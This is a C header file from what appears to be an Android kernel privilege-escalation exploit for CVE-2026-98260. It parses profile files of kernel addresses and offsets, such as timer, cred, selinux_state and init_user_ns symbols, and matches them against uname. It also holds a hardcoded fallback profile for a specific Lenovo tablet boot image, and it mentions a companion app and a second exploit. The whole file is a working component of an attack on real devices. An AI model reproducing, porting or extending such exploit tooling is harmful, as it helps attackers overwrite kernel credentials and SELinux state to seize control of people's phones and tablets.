/*
 * SPDX-License-Identifier: MIT
 * Copyright (C) 2026 woshigenm <woshigenm@gmail.com>
 * Adapted for the boot.img kernel by Shunyung Wang, 2026.
 */

/*
 * CVE-2026-98260 kernel profile loader.
 *
 * Profiles are key=value text files shared with the app and the 99491
 * exploit (app/assets/profiles/<id>.profile).  When CVE_PROFILE points to a
 * profile file, that file is loaded and must match uname -r exactly;
 * otherwise the compiled fallback row below is used (still exact-release
 * pinned so a different build refuses to run).
 *
 * Required keys: release, timer_site, timer_low21, cred_low21, selinux_state.
 * Optional keys: display_name (label), verified, timer_alloc, task_site,
 * task_low21, root_user, init_user_ns, init_groups, init_ucounts.
 * Unknown keys (for example the 99491 offsets) are ignored.
 */
#ifndef CVE98260_KERNEL_PROFILE_H
#define CVE98260_KERNEL_PROFILE_H

#include <ctype.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/utsname.h>

struct cve98260_profile {
    const char *release;
    const char *label;
    int verified;
    /* Boot-assigned trace event IDs.  Zero means "probe at runtime". */
    unsigned trace_kmem_alloc;
    unsigned trace_kmalloc;
    unsigned trace_mm_page_free;
    unsigned trace_mm_page_alloc;
    unsigned long long timer_site;
    unsigned long long timer_low21;
    unsigned long long task_site;
    unsigned long long task_low21;
    unsigned long long cred_low21;
    unsigned long long selinux_state;
    unsigned long long root_user;
    unsigned long long init_user_ns;
    unsigned long long init_groups;
    unsigned long long init_ucounts;
    unsigned long long timer_alloc;
};

/* sizeof(struct k_itimer) on the boot.img kernel (6.1.172). */
#ifndef CVE98260_TIMER_ALLOC_FALLBACK
#define CVE98260_TIMER_ALLOC_FALLBACK 0x108ULL
#endif

/* Built-in fallback profile (Lenovo TB375FC boot.img). */
static const struct cve98260_profile cve98260_profiles[] = {
    {
        "6.1.172-android14-11-g1c369adfa332-ab16037590",
        "boot.img 6.1.172-android14-11 (static adaptation by Shunyung Wang)",
        0,
        0, 0, 0, 0,
        0xffffffc008192f80ULL, 0x192f80ULL,
        0xffffffc0080aba1cULL, 0x0aba1cULL,
        0x0e4b4cULL,
        0xffffffc00a27c848ULL,
        0xffffffc00a0505c0ULL,
        0xffffffc00a050330ULL,
        0xffffffc00a0518e0ULL,
        0xffffffc00a051e48ULL,
        CVE98260_TIMER_ALLOC_FALLBACK,
    },
};

static const struct cve98260_profile *cve98260_active_profile;

/* Required allocation size for the timer trace probe. */
#define CVE98260_TIMER_ALLOC \
    (cve98260_active_profile ? cve98260_active_profile->timer_alloc \
                             : CVE98260_TIMER_ALLOC_FALLBACK)

/* Storage for a profile loaded from CVE_PROFILE. */
static char cve98260_loaded_release[256];
static char cve98260_loaded_label[256];
static struct cve98260_profile cve98260_loaded_profile;

static int cve98260_profile_u64(const char *v, unsigned long long *out)
{
    char *end = NULL;
    unsigned long long n;

    while (*v && isspace((unsigned char)*v))
        v++;
    if (!*v)
        return -1;
    n = strtoull(v, &end, 0);
    if (end == v)
        return -1;
    while (*end && isspace((unsigned char)*end))
        end++;
    if (*end)
        return -1;
    *out = n;
    return 0;
}

static int cve98260_profile_load_file(const char *path)
{
    FILE *f = fopen(path, "r");
    char line[512];
    struct cve98260_profile *p = &cve98260_loaded_profile;
    unsigned long long v;
    int have_release = 0;

    if (!f)
        return -1;
    memset(p, 0, sizeof(*p));
    memset(cve98260_loaded_release, 0, sizeof(cve98260_loaded_release));
    memset(cve98260_loaded_label, 0, sizeof(cve98260_loaded_label));
    while (fgets(line, sizeof(line), f)) {
        char *eq = strchr(line, '=');
        char *k = line, *val, *e;

        if (!eq || line[0] == '#')
            continue;
        *eq = 0;
        val = eq + 1;
        while (*k && isspace((unsigned char)*k))
            k++;
        e = k + strlen(k);
        while (e > k && isspace((unsigned char)e[-1]))
            *--e = 0;
        while (*val && isspace((unsigned char)*val))
            val++;
        e = val + strlen(val);
        while (e > val && isspace((unsigned char)e[-1]))
            *--e = 0;
        if (!*k || !*val)
            continue;
        if (!strcmp(k, "release")) {
            strncpy(cve98260_loaded_release, val,
                    sizeof(cve98260_loaded_release) - 1);
            have_release = 1;
        } else if (!strcmp(k, "display_name") || !strcmp(k, "label")) {
            strncpy(cve98260_loaded_label, val,
                    sizeof(cve98260_loaded_label) - 1);
        } else if (!strcmp(k, "verified") || !strcmp(k, "verified_98260")) {
            p->verified = atoi(val);
        } else if (!cve98260_profile_u64(val, &v)) {
            if (!strcmp(k, "timer_site"))
                p->timer_site = v;
            else if (!strcmp(k, "timer_low21"))
                p->timer_low21 = v;
            else if (!strcmp(k, "task_site"))
                p->task_site = v;
            else if (!strcmp(k, "task_low21"))
                p->task_low21 = v;
            else if (!strcmp(k, "cred_low21"))
                p->cred_low21 = v;
            else if (!strcmp(k, "selinux_state"))
                p->selinux_state = v;
            else if (!strcmp(k, "root_user"))
                p->root_user = v;
            else if (!strcmp(k, "init_user_ns"))
                p->init_user_ns = v;
            else if (!strcmp(k, "init_groups"))
                p->init_groups = v;
            else if (!strcmp(k, "init_ucounts"))
                p->init_ucounts = v;
            else if (!strcmp(k, "timer_alloc"))
                p->timer_alloc = v;
        }
    }
    fclose(f);
    if (!have_release)
        return -1;
    if (!p->timer_alloc)
        p->timer_alloc = CVE98260_TIMER_ALLOC_FALLBACK;
    if (!cve98260_loaded_label[0])
        strncpy(cve98260_loaded_label, cve98260_loaded_release,
                sizeof(cve98260_loaded_label) - 1);
    p->release = cve98260_loaded_release;
    p->label = cve98260_loaded_label;
    if (!p->timer_site || !p->timer_low21 || !p->cred_low21 ||
        !p->selinux_state)
        return -1;
    return 0;
}

static const struct cve98260_profile *cve98260_profile_select(void)
{
    struct utsname u;
    const char *path = getenv("CVE_PROFILE");
    size_t i;

    if (uname(&u) != 0)
        return NULL;
    if (path && *path) {
        /* An explicit profile must load and match this kernel exactly. */
        if (cve98260_profile_load_file(path) != 0)
            return NULL;
        if (strcmp(u.release, cve98260_loaded_profile.release) != 0)
            return NULL;
        return &cve98260_loaded_profile;
    }
    for (i = 0; i < sizeof(cve98260_profiles) / sizeof(cve98260_profiles[0]); i++)
        if (!strcmp(u.release, cve98260_profiles[i].release))
            return &cve98260_profiles[i];
    return NULL;
}

#endif /* CVE98260_KERNEL_PROFILE_H */
